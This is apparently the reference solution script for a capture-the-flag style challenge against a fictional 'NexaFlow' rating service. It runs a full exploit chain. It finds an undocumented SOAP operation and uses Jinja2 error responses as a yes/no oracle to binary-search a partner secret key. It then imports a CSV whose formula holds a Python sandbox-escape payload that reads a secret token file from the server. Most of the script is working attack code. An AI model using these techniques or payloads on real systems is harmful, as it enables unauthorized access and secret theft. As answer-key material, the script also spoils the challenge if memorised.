#!/usr/bin/env python3
"""SOAP-INS-03 Partner rate cards: a valid/invalid answer to an imported formula. Reference solution.

    python3 solution.py --app http://127.0.0.1:8580

The chain:
1. SOAP   RatingService's WSDL lists ValidateRateCard, which the Developers page leaves out. It renders a rate
          card's description (Jinja2, sandboxed) and answers only valid=true or a fault naming the exception.
2. SOAP   The description context holds the partner's key (partner.key). {% if <condition> %}{% else %}{{ 1 // 0 }}
          {% endif %} turns any condition into valid / ZeroDivisionError: a binary search with >= reads the key.
3. page   Sales & billing -> Partner rate cards imports a CSV whose every row carries the partner's key. With the key,
          a tier's discount formula is accepted as the partner's own.
4. SOAP   QuoteWithRateCard evaluates the tier's formula with eval() and no builtins, which is no sandbox:
          ().__class__.__base__.__subclasses__() reaches warnings.catch_warnings, its module's builtins and open().
          The RatingService gateway rules (__, import, open() never see an imported formula.
Python 3 standard library only. Exit status 0: the node token was returned; 1: a step was blocked (the patched
build stops at step 2).
"""
from __future__ import annotations

import argparse
import csv
import html
import http.cookiejar
import io
import re
import sys
import urllib.error
import urllib.parse
import urllib.request
import xml.etree.ElementTree as ET

SERVICE = "/soap/RatingService"
NS = "urn:nexaflow:rating"
SOAP_ENV = "http://schemas.xmlsoap.org/soap/envelope/"
WSDL_NS = "http://schemas.xmlsoap.org/wsdl/"
PARTNER = "KRP-NORD"
ACCOUNT = "KRD-10053"
HEX = "0123456789abcdef"
KEY_LENGTH = 16
TOKEN_FILE = "/srv/worker/secrets/node-token"
TOKEN_RE = re.compile(r"\b[0-9a-f]{32}\b")
ESCAPE = ("[c for c in ().__class__.__base__.__subclasses__() if c.__name__ == 'catch_warnings'][0]()"
          f"._module.__builtins__['open']('{TOKEN_FILE}').read().strip()")
HEADER = ("partner_code", "partner_key", "tier", "min_quantity", "discount_formula")


class Blocked(Exception):
    """A step did not work: the patched build stops the chain here."""


class SoapAnswer:
    """A SOAP response: the element in the Body, or its fault."""

    def __init__(self, status: int, headers, raw: bytes):
        self.status, self.headers, self.raw = status, headers, raw
        self.text = raw.decode("utf-8", "replace")
        try:
            body = ET.fromstring(raw).find(f"{{{SOAP_ENV}}}Body")
            self.element = body[0] if body is not None and len(body) else None
        except ET.ParseError:
            self.element = None

    @property
    def fault(self) -> str | None:
        if self.element is not None and self.element.tag == f"{{{SOAP_ENV}}}Fault":
            return self.element.findtext("faultstring") or ""
        return None

    def value(self, name: str) -> str | None:
        return None if self.element is None or self.fault is not None else self.element.findtext(name)


class NexaFlow:
    """NexaFlow through the gateway: a signed-in browser session for pages, the account's API key for SOAP."""

    def __init__(self, app: str, user: str, password: str):
        self.base = app.rstrip("/")
        self.opener = urllib.request.build_opener(urllib.request.HTTPCookieProcessor(http.cookiejar.CookieJar()))
        self.post_form("/login", {"username": user, "password": password})
        match = re.search(r"nfk_[0-9a-f]{32}", self.page("/account"))
        if not match:
            raise Blocked(f"step 0: could not sign in to NexaFlow as {user}")
        self.key = match.group(0)

    def page(self, path: str) -> str:
        with self.opener.open(self.base + path, timeout=60) as resp:
            return resp.read().decode()

    def post_form(self, path: str, fields: dict) -> tuple[int, str]:
        token = re.search(r'name="csrf_token" value="([^"]+)"', self.page(path)).group(1)
        data = urllib.parse.urlencode({**fields, "csrf_token": html.unescape(token)}).encode()
        try:
            with self.opener.open(self.base + path, data, timeout=60) as resp:
                return resp.status, resp.read().decode()
        except urllib.error.HTTPError as err:
            return err.code, err.read().decode()

    def soap(self, op: str, body: str) -> SoapAnswer:
        data = (f'<?xml version="1.0" encoding="utf-8"?>\n<soap:Envelope xmlns:soap="{SOAP_ENV}">'
                f"<soap:Body>{body}</soap:Body></soap:Envelope>").encode()
        req = urllib.request.Request(self.base + SERVICE, data=data, method="POST", headers={
            "X-API-Key": self.key, "Content-Type": "text/xml; charset=utf-8", "SOAPAction": f'"{NS}#{op}"'})
        try:
            with urllib.request.urlopen(req, timeout=60) as resp:
                return SoapAnswer(resp.status, resp.headers, resp.read())
        except urllib.error.HTTPError as err:
            return SoapAnswer(err.code, err.headers, err.read())


def validate(nf: NexaFlow, description: str) -> SoapAnswer:
    return nf.soap("ValidateRateCard", f'<r:ValidateRateCard xmlns:r="{NS}"><partnerCode>{PARTNER}</partnerCode>'
                                       f"<name>Spring price list</name><tier>Volume</tier><description>"
                                       f"{html.escape(description, quote=False)}</description></r:ValidateRateCard>")


class Oracle:
    """valid=true when a condition holds, a ZeroDivisionError fault when it does not."""

    def __init__(self, nf: NexaFlow):
        self.nf, self.checks = nf, 0

    def holds(self, condition: str) -> bool:
        self.checks += 1
        r = validate(self.nf, "{%% if %s %%}{{ partner.name }}{%% else %%}{{ 1 // 0 }}{%% endif %%}" % condition)
        if r.fault is None and r.value("valid") == "true":
            return True
        if r.fault is not None and "ZeroDivisionError" in r.fault:
            return False
        raise Blocked(f"step 2: the description {condition!r} gave no answer ({r.status}: {r.fault})")


def quote(nf: NexaFlow, card_id: str, quantity: int = 120) -> SoapAnswer:
    return nf.soap("QuoteWithRateCard", f'<r:QuoteWithRateCard xmlns:r="{NS}"><rateCardId>{card_id}</rateCardId>'
                                        f"<customerAccount>{ACCOUNT}</customerAccount><subtotal>12500.00</subtotal>"
                                        f"<quantity>{quantity}</quantity></r:QuoteWithRateCard>")


def rate_card_csv(key: str, formula: str) -> str:
    out = io.StringIO()
    writer = csv.writer(out, lineterminator="\n", quoting=csv.QUOTE_MINIMAL)
    writer.writerow(HEADER)
    writer.writerow([PARTNER, key, "Standard", 0, "0"])
    writer.writerow([PARTNER, key, "Volume", 100, formula])
    return out.getvalue()


def step1_operations(nf: NexaFlow) -> list[str]:
    wsdl = ET.fromstring(nf.page(SERVICE + "?wsdl").encode())
    operations = sorted({op.get("name") for op in wsdl.iter(f"{{{WSDL_NS}}}operation")})
    documented = nf.page("/developers")
    hidden = [op for op in operations if op not in documented]
    print(f"[1] WSDL operations {operations}; not on the Developers page: {hidden}")
    if "ValidateRateCard" not in hidden:
        raise Blocked("step 1: the WSDL holds no undocumented operations")
    legit = validate(nf, "{{ partner.name }} {{ card.tier }} prices")
    broken = validate(nf, "{{ card.tier | nosuchfilter }}")
    print(f"    ValidateRateCard: a valid description -> valid={legit.value('valid')}; "
          f"a broken one -> fault {broken.fault!r}")
    return hidden


def step2_partner_key(nf: NexaFlow) -> str:
    oracle = Oracle(nf)
    if not (oracle.holds("1 == 1") and not oracle.holds("1 == 2")):
        raise Blocked("step 2: the answer does not depend on the condition")
    if not oracle.holds("partner.key is defined"):
        raise Blocked("step 2: the description context holds no partner key")
    if not oracle.holds(f"partner.key|length == {KEY_LENGTH}"):
        raise Blocked(f"step 2: the partner key is not {KEY_LENGTH} characters long")
    key = ""
    for _ in range(KEY_LENGTH):                     # key >= prefix + c holds when the next character is c or later
        low, high = 0, len(HEX) - 1
        while low < high:
            mid = (low + high + 1) // 2
            if oracle.holds(f"partner.key >= '{key + HEX[mid]}'"):
                low = mid
            else:
                high = mid - 1
        key += HEX[low]
    if not oracle.holds(f"partner.key == '{key}'"):
        raise Blocked(f"step 2: the extracted key {key} does not match")
    print(f"[2] ValidateRateCard {{% if partner.key >= '…' %}}…{{{{ 1 // 0 }}}}: {PARTNER} key {key} "
          f"({oracle.checks} checks, confirmed with ==)")
    return key


def step3_import(nf: NexaFlow, key: str) -> str:
    status, page = nf.post_form("/pricing/rate-cards", {"name": "Nordvik spring price list",
                                                         "csv": rate_card_csv(key, ESCAPE)})
    match = re.search(r"imported as (rc_[0-9a-f]{8}) \((\d+) tiers for ([A-Z-]+)\)", page)
    if not match:
        error = re.search(r'class="flash flash-error"[^>]*>(.*?)</', page, re.S)
        raise Blocked(f"step 3: the rate card was not imported ({status}: "
                      f"{html.unescape(error.group(1)).strip() if error else 'no answer'})")
    print(f"[3] Sales & billing → Partner rate cards: {match.group(1)} imported "
          f"({match.group(2)} tiers for {match.group(3)})")
    return match.group(1)


def step4_node_token(nf: NexaFlow, card_id: str) -> str:
    r = quote(nf, card_id)
    token = TOKEN_RE.search(r.value("discount") or "") if r.fault is None else None
    if not token:
        raise Blocked(f"step 4: the rate card's formula did not reach the node token ({r.status}: {r.fault})")
    print(f"[4] QuoteWithRateCard {card_id}, quantity 120: tier {r.value('tier')}, discount {r.value('discount')}")
    return token.group(0)


def solve(args) -> str:
    nf = NexaFlow(args.app, args.user, args.password)
    print(f"[0] signed in as {args.user}; API key {nf.key[:8]}…")
    step1_operations(nf)
    key = step2_partner_key(nf)
    card_id = step3_import(nf, key)
    return step4_node_token(nf, card_id)


def main() -> int:
    parser = argparse.ArgumentParser(description=__doc__.splitlines()[0])
    parser.add_argument("--app", default="http://127.0.0.1:8580", help="NexaFlow base URL")
    parser.add_argument("--user", default="marcus.lindqvist")
    parser.add_argument("--password", default="NexaFlow!2026")
    args = parser.parse_args()
    try:
        token = solve(args)
    except Blocked as exc:
        print(f"BLOCKED at {exc}")
        return 1
    print(f"OBJECTIVE: the rating service's node token is {token}")
    return 0


if __name__ == "__main__":
    sys.exit(main())
